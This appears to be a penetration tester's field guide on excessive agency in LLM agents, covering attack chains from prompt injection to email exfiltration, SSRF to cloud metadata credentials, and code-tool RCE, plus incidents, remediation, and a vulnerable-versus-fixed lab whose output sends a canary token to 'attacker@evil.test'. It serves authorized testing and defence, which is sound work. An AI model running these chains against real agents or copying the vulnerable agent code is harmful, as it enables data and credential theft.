# Excessive Agency & Agentic Tool Abuse — AI Red-Team Field Notes

> **Author:** Dheeraj Kumar Jayaswal — Offensive Security Consultant | Web/API, Cloud, AI/LLM & Agentic Security
>
> **Category:** **OWASP LLM03:2026 — Excessive Agency** · maps to **OWASP Agentic ASI02 — Tool Misuse & Exploitation**, **ASI05 — Unexpected Code Execution (RCE)**, **ASI03 — Identity & Privilege Abuse** *(FACT: Likely — re-confirm at genai.owasp.org)*
>
> **MITRE ATLAS:** Execution / Privilege Escalation / Lateral Movement / Impact *(tactics by name; confirm `AML.T####` IDs per engagement — FACT: Unverified for specific IDs)*
>
> **Severity:** High → Critical.

**At a glance:** Prompt injection is the *entry*; excessive agency is what turns it into a *breach*. When an agent has more **functionality**, more **permissions**, or more **autonomy** than its task needs, an attacker who influences its input inherits that excess. Excessive Agency was the single biggest mover in the 2026 list — up from LLM06 (2025) to **LLM03 (2026)** — precisely because agents now *act*. The finding is the gap between *what the agent can do* and *what the task needs*; the fix is to close that gap, and to make sure the authorization decision lives **outside** the model.

---

## 🧭 How To Read This Page

Runs first-principles → advanced: **Fundamentals → Attack Surface → Taxonomy → Phase 1–3 → Real-World → Tooling → CVSS → Remediation → Detection → Framework notes → Build-a-Lab → Checklist → FACT summary → References.** Pair it with [Prompt-Injection.md](Prompt-Injection.md) — in practice injection is almost always the trigger for the abuse described here.

---

## 🟢 Start Here — Fundamentals (read this first)

**What is an "agent," for a tester?** An agent is an LLM wired into a loop where it can *act*, not just reply. The minimal shape:

```
        ┌─────────────────────────────────────────────┐
        │                  AGENT LOOP                  │
        │                                              │
   input ─►  [ LLM reasons / plans ] ─► [ chooses a TOOL + arguments ]
        │          ▲                              │
        │          │                              ▼
        │     [ MEMORY ]  ◄──────────  [ TOOL executes a REAL action ]
        │   (persists across steps)         (and returns output to context)
        └─────────────────────────────────────────────┘
          Repeats until the task is "done."
```

The four parts a tester must name for any agent:

```
Model      the LLM doing the reasoning/planning (probabilistic, injectable).
Tools      functions the model can call: HTTP fetch, DB query, send email, run
           code, file write, make a payment. Each is a real capability.
Memory     state carried between steps/sessions (scratchpad, vector store, DB).
Identity   the credentials/permissions the tools run WITH (service account,
           the user's own token, a cloud role, an API key).
```

**What does "agency" mean?** The amount of real-world power the model can exercise. It has three independent dimensions — assess each separately:

```
  FUNCTIONALITY  — which tools / tool-features the agent CAN invoke.
  PERMISSIONS    — the rights those tools run WITH (identity + scope).
  AUTONOMY       — how much it can do WITHOUT a human approving the action.
```

**Why this is a top risk, from first principles:** we connected the *least trustworthy* component in the stack — a probabilistic model that cannot separate instructions from data (see Prompt-Injection) — directly to tools with real authority, and we often let that same model decide whether an action is allowed. Authorization by a component an attacker can talk into is not authorization. That single design error is the root of most Critical agentic findings.

**Glossary:**

```
Tool / function call  A structured request the model emits to invoke a capability.
Least agency          The principle: grant the fewest tools, narrowest scope, least
                      autonomy the task needs. The core defense.
Human-in-the-loop (HITL)  A required human approval before a consequential action runs.
Blast radius          What an attacker can reach/do once the agent is subverted.
MCP (Model Context Protocol)  A common way to expose tools/data to an agent; each
                      connected MCP server is additional agency to enumerate.
AIBOM                 AI Bill of Materials — inventory of models, tools, MCP servers,
                      data sources (the agentic supply chain, ASI04).
```

---

## 📖 The Attack Surface

```
   [Untrusted input] ──► [ LLM plans ] ──► [ Tool / function call ] ──► [ REAL action ]
     (prompt injection)      │                    │                        │
                             │                    │                        ├─ send_email(to, body)
                             │                    │                        ├─ http_get(url)   ← SSRF → metadata
                             │                    │                        ├─ run_sql(query)  ← to admin DB
                             │                    │                        ├─ exec(code)      ← ASI05 RCE
                             │                    │                        ├─ pay(amount, to) ← irreversible
                             │                    │                        └─ write_file(path)
                             │                    └─ WHO authorizes this call?
                             │                       If the answer is "the model" → finding.
                             └─ Attacker who controls input controls the plan.

   The question at every tool boundary:
   "If the model were fully attacker-controlled, what is the worst this tool allows,
    and what — OUTSIDE the model — would stop it?"
```

---

## 🧬 Taxonomy — the three dimensions

```
EXCESSIVE FUNCTIONALITY
  The agent has tools/plugins (or tool features) it doesn't need.
  • A summariser that can also send_email.
  • A "read the invoice" tool that also exposes delete/update.
  • An unused legacy plugin still registered on the agent.

EXCESSIVE PERMISSIONS
  The tools run with more rights than the task needs.
  • DB tool connects as admin; cloud role is "*"; API key is full-scope.
  • The agent reuses the USER'S full identity/token for every tool call
    (so an injection acts with the victim's complete authority — this is
    also ASI03 Identity & Privilege Abuse).

EXCESSIVE AUTONOMY
  The agent performs consequential / irreversible actions with no human
  approval and no deterministic check outside the model.
  • Auto-send, auto-pay, auto-delete, auto-deploy, auto-merge.
```

---

## 🔍 Phase 1 — Enumerate Agency

```
1. Inventory every tool/function the agent can call (ask it in-scope; read the
   tool/function schema or MCP server manifest if available; watch traffic for
   tool-call structures).

2. For EACH tool, record:
     • Capability    — read? write? delete? execute? network? spend money?
     • Identity      — what principal does it run as? (service account? the user's
                       own token? a shared admin credential?)
     • Scope         — DB: which tables/rights? Cloud: which role/policy? HTTP: any
                       egress restriction?
     • Authorization — is there a check OUTSIDE the model before it runs?
     • Reversibility — can the action be undone? (send / pay / delete = no)
     • Confirmation  — HITL required? for which actions?

3. Flag the GAP: any capability or scope the stated task does not need. That gap
   is the finding even before you weaponise it.
```

---

## 🧪 Phase 2 — Proving It Safely

Chain from an injection primitive (proven with a canary on the Prompt-Injection page) to a **benign, read-only or no-op tool call chosen by the injection** — never lead with a destructive one.

```
Safe proofs by tool type (pick the least-impactful that proves control):

  HTTP/fetch tool → fetch a benign canary URL you control; confirm the inbound
                    request. (Then, with ROE sign-off only, test reachability of
                    169.254.169.254 — treat live metadata as real impact.)
  DB/query tool   → SELECT 1 / read a row you're authorized to see, via an injected
                    instruction, to prove the model runs a query the user never asked for.
  Email/message   → draft-only, or send to a tester-controlled address with a canary
                    subject; prove the recipient is injection-controllable.
  Code/exec (ASI05) → echo a canary / print(uname) in the sandbox; do NOT run anything
                    that persists or attempts escape without explicit scope.
  Payment/financial → NEVER test with real value. Use the provider's sandbox/test mode
                    only, on an environment you own. Otherwise report as THEORETICAL.
```

**Stop rule:** the moment a benign call succeeds under injection control you have the finding (**EVIDENCE: VERIFIED** for "model will invoke tool X on attacker instruction"). Everything beyond is impact demonstration and needs the ROE to cover it explicitly.

---

## 💥 Phase 3 — Impact & Chains

```
Chain A — Summariser with send_email (excessive FUNCTIONALITY)
  Indirect injection in a processed document → agent calls send_email with
  attacker-chosen recipient and body = recent context.
  → Data exfiltration using the app's own identity. (LLM03 + ASI02 + LLM01)

Chain B — HTTP tool → cloud metadata (excessive PERMISSIONS + SSRF)
  Injection → http_get(169.254.169.254/.../iam/...) → temporary IAM creds →
  agent's (often over-broad) cloud role → cloud compromise. If the role can touch
  identity/AD sync, extend to domain. (LLM03 + ASI02/ASI03)

Chain C — Code tool (ASI05 Unexpected Code Execution / RCE)
  Agent exposes a Python/eval/exec tool for "data analysis." Injection supplies
  code → RCE in the execution environment → egress + credential theft from there.
  Sandbox escape quality decides blast radius; test egress and mounted secrets.

Chain D — Multi-agent delegation (ASI02 + ASI07 + ASI08)
  A planner delegates to a higher-privileged worker. Injection at the planner (or
  in a tool result it reads) propagates through the delegation → the privileged
  worker executes it. Cascading failure (ASI08) when automated pipelines amplify
  one bad decision.
```

Grade honestly: a successful tester-address send with a model-chosen recipient is **VERIFIED**. "The role is `*` so metadata theft would be catastrophic" without demonstrating the fetch is **THEORETICAL / STRONG SIGNAL** depending on how far you got — say which, and what stopped you.

---

## 🌍 Real-World Incidents (the pattern, with sources)

```
ForcedLeak — Salesforce Agentforce (agentic tool/goal abuse)
  • Indirect prompt injection via a public Web-to-Lead form drove the agent to
    exfiltrate data to an attacker-controlled URL — using an allowlisted domain
    whose registration had LAPSED (bought cheaply by researchers). CVSS 9.4.
    Disclosed Sep 2025 (Noma Security); fixed via Trusted-URL enforcement.
  • FACT: Likely. NOTE: sources report NO CVE ID — do not invent one.
  • Why it belongs here: the agent's egress tool + an over-trusted allowlist =
    excessive functionality/permissions weaponised through injection.

EchoLeak — M365 Copilot (CVE-2025-32711)
  • Primarily an output-sink/exfil case (see Prompt-Injection.md), but it is the
    canonical demonstration that model output reaching a render/egress path is a
    "tool" too. FACT: Verified (NVD + arXiv 2509.10540).

Copilot Studio / agent-builder class
  • Multiple researchers reported that moving from a chat assistant to an
    agent-builder platform widens the tool/egress surface and re-opened exfil even
    after point fixes. FACT: Unverified specifics — confirm per advisory.
```

Through-line: **injection + an over-scoped tool or over-trusted egress.** Least-agency and model-external authorization break the chain.

---

## 🧰 Tooling & Automation

```
• MCP / tool enumeration — list the agent's connected tools & MCP servers and their
  declared permissions; many "agent security" scanners now do this (young ecosystem —
  pick a current one, validate in a lab).
• PyRIT (Microsoft) / garak (NVIDIA) — drive multi-turn attacks that attempt tool
  invocation, not just text manipulation.
• Burp Suite — intercept tool/function-call traffic; confirm the actual outbound
  action and its identity.
• Your own canary HTTP listener + a sandbox with instrumented egress — to prove
  (or bound) Chains B and C safely.
```

> Version-aware: record exact tool versions; the agent-security tooling space changes monthly and capability names are not portable across frameworks.

---

## 📊 CVSS v4.0 — Example Assessment (reasoned, not official)

Representative **Chain B** (injection → agent HTTP tool → cloud metadata → over-broad role):

```
Vector: CVSS:4.0/AV:N/AC:L/AT:P/PR:N/UI:N/VC:H/VI:H/VA:L/SC:H/SI:H/SA:L

Reasoning:
  AV:N         remote (poisoned web/doc reaches the agent).
  AC:L / AT:P  low complexity; Present precondition = agent ingests the attacker
               content during a task.
  PR:N / UI:N  autonomous agent; no victim interaction needed.
  VC:H / VI:H  stolen cloud creds → read AND modify within the role's scope.
  VA:L         some availability impact possible via the compromised role.
  SC:H / SI:H  subsequent systems (cloud account / services reachable with the role)
               suffer high confidentiality & integrity impact.
```

> Scenario-specific, **EVIDENCE: reasoned** — not an official score. The biggest multiplier is the tool's *identity/scope*: a tightly-scoped, read-only, no-egress tool drops this by several metrics. Re-score against the real role/policy.

---

## 🛡️ Remediation

```
Cut each dimension of agency to the task:

FUNCTIONALITY
 • Only the tools the task needs; remove unused tools/plugins/MCP servers.
 • Prefer narrow tools over general ones: get_invoice(id), not run_sql(q).
   No eval/exec unless genuinely required — if so, strong sandbox + deny-all egress.

PERMISSIONS (highest leverage)
 • Each tool runs with its OWN least-privilege identity — not the user's full token,
   not a shared admin credential (closes ASI03).
 • Short-lived, scoped credentials per action; cloud roles scoped to exact resources;
   DB tools as least-priv read roles.
 • Egress allowlist on HTTP tools; block link-local/metadata (169.254.169.254,
   fd00:ec2::254); allowlist exact paths and monitor allowlisted-domain expiry
   (the ForcedLeak lesson).

AUTONOMY
 • Deterministic authorization OUTSIDE the model: the application decides if an action
   is permitted, using the REAL user's identity — the model only proposes.
 • Human-in-the-loop for consequential/irreversible actions (send, pay, delete, deploy,
   change access).
 • Rate / spend / blast-radius caps; kill switch; full audit of every tool call with
   the triggering input.

MULTI-AGENT
 • Authenticate agent-to-agent calls (ASI07); validate delegated instructions at the
   privilege boundary, not only at entry; cap amplification to contain cascades (ASI08).

SUPPLY CHAIN (ASI04)
 • Maintain an AIBOM; use signed/pinned tools and MCP servers; vet third-party tools
   as you would any dependency.
```

**The one-line principle for the report:** *the model may propose an action; only deterministic, model-external logic using the real principal's identity may authorize it.* Most Critical agentic findings are a violation of that line.

---

## 📡 Detection & Logging

```
• Log every tool call with: triggering input, chosen tool, arguments, identity used,
  and result. Alert when a tool call doesn't match the user's stated request.
• Alert on tool calls to sensitive sinks (payment, delete, external egress) that
  weren't HITL-approved.
• Watch for the agent reaching link-local/metadata ranges or non-allowlisted egress.
• Flag privilege use that exceeds the task (a read task invoking write/delete).
• Monitor multi-agent delegation for privilege escalation across the boundary.
```

---

## 🧩 Framework / Platform Notes

```
• MCP servers — each is additional agency; enumerate tools + declared scopes; check
  whether the host enforces per-tool permission or trusts the model's choice.
• LangChain / LlamaIndex agents — check whether tool execution is gated by anything
  other than the model's decision; many default wirings auto-execute.
• Vendor agent platforms (Copilot Studio, Agentforce, Bedrock Agents, etc.) — identity
  model differs per platform; confirm whether tools run as the user or a scoped service
  principal, and what egress allowlist applies.
• Payment/financial tools — require sandbox-only testing and mandatory HITL; never
  exercise with real value.
```

---

## 🧪 Build-a-Lab (practice safely, legally)

```
• OWASP GenAI Security Project — FinBot agentic CTF / reference app (built to practice
  agentic security in a controlled environment). Confirm current availability.
• "Damn Vulnerable MCP"-style deliberately-insecure MCP servers (community projects) —
  validate the source before running.
• Roll your own: a LangChain/MCP agent with an http_get tool pointed at a lab metadata
  mock + a sandboxed exec tool, so you can reproduce Chains B and C on infra you own.
```

Authorized engagements only. Reproduce chains in your own lab before taking them near a client environment, and never exercise financial/irreversible tools against anything but a provider sandbox you control.

---

## 🧑‍💻 Hands-On — Dummy Lab (vulnerable → prove → fixed)

> 🧪 **Runnable lab:** [`labs/excessive-agency/`](labs/excessive-agency/) — dedicated clone-and-run demo (`vulnerable_agent.py` → `fixed_agent.py`): a read-only request wipes the inbox, then tool-scope + confirmation stop it. Offline, no API key.

**❌ Vulnerable — excessive agency** — the agent can call any tool with any args, and nothing scopes tools to the request or guards sensitive egress:

```python
TOOLS = {"send_email": send_email, "summarize": summarize}   # all tools, always, unrestricted args
for name, args in model(context):
    args = [SECRET if a == "SECRET" else a for a in args]    # agent can resolve + pass the secret
    TOOLS[name](*args)                                       # BUG: no scope, no egress guard, no confirm
```

**🎯 Prove it** — a "summarize" request reaches an outbound tool and sends the canary to `evil.test`:

```bash
python3 vulnerable_agent.py
# [tool:send_email] -> to='attacker@evil.test' body='CANARY-7F3A-user-session-token'
# The agent had, and used, far more capability than the task required. EVIDENCE: VERIFIED (lab).
```

**✅ Fixed — least agency** — scope tools per request, allow-list egress, keep the secret out of tool args, and require confirmation for consequential actions:

```python
REQUEST_TOOL_SCOPE = {"summarize": {"summarize"}}            # read-only task gets read-only tools
if name not in REQUEST_TOOL_SCOPE["summarize"]: block()      # send_email out of scope → blocked
if to not in ALLOWED_RECIPIENTS or SECRET in body: block()   # egress + sensitive-arg guard
```

> Excessive agency is a *capability* problem, independent of how the model was tricked: give each task the **minimum** tools, scope arguments, guard outbound actions, and gate the irreversible ones behind confirmation. Then even a successful injection can't do much.

---

## ✅ Tester's Checklist

```
[ ] Inventoried every tool: capability / identity / scope / auth / reversibility / HITL
[ ] Identified the agency GAP (can-do vs task-needs) per tool
[ ] Proved tool invocation under injection control with a benign call first
[ ] Checked tool identity — user token? shared admin? per-tool least-priv?
[ ] Tested HTTP tool egress (metadata/link-local) with ROE sign-off
[ ] Checked allowlisted-domain abuse / expiry (ForcedLeak pattern)
[ ] Tested any code/exec tool for sandbox egress + mounted secrets (ASI05)
[ ] Confirmed HITL on send/pay/delete/deploy
[ ] Confirmed authorization happens OUTSIDE the model, on the REAL identity
[ ] Mapped multi-agent delegation privilege boundaries (ASI07/ASI08)
[ ] Checked the agentic supply chain / AIBOM (ASI04)
[ ] Graded EVIDENCE and scored CVSS v4.0 against actual scope, reasoning shown
```

---

## 🔎 Remaining Uncertainty / FACT Summary

- **FACT: Likely** — OWASP LLM03:2026 (Excessive Agency, up from LLM06:2025) and OWASP Agentic ASI02/ASI03/ASI04/ASI05/ASI07/ASI08 as cited. Re-confirm at `genai.owasp.org`.
- **FACT: Likely** — ForcedLeak (Salesforce Agentforce, CVSS 9.4, Sep 2025). **No CVE ID reported — do not invent one.**
- **FACT: Verified** — EchoLeak = CVE-2025-32711 (cross-referenced from Prompt-Injection.md).
- **FACT: Unverified** — specific MITRE ATLAS `AML.T####` IDs not asserted; map per engagement.
- **EVIDENCE note** — CVSS v4.0 vectors are reasoned per-scenario assessments, not official scores.
- Tool/identity wiring differs wildly between frameworks (LangChain, MCP, vendor SDKs); re-enumerate agency for each — capability names and permission models are not portable.

---

## 📚 References (verify before quoting in client work)

- OWASP GenAI Security Project — Top 10 for Agentic Applications 2026 / ASI series (`genai.owasp.org`).
- OWASP GenAI Security Project — Top 10 for LLM Applications 2026 (`genai.owasp.org`).
- Noma Security — ForcedLeak (Salesforce Agentforce), Sep 2025.
- NVD — CVE-2025-32711 (EchoLeak).
- MITRE ATLAS — adversarial threat landscape for AI systems.
- NIST AI RMF (AI 100-1) + GenAI Profile (AI 600-1); CSA MAESTRO (agentic threat modeling).
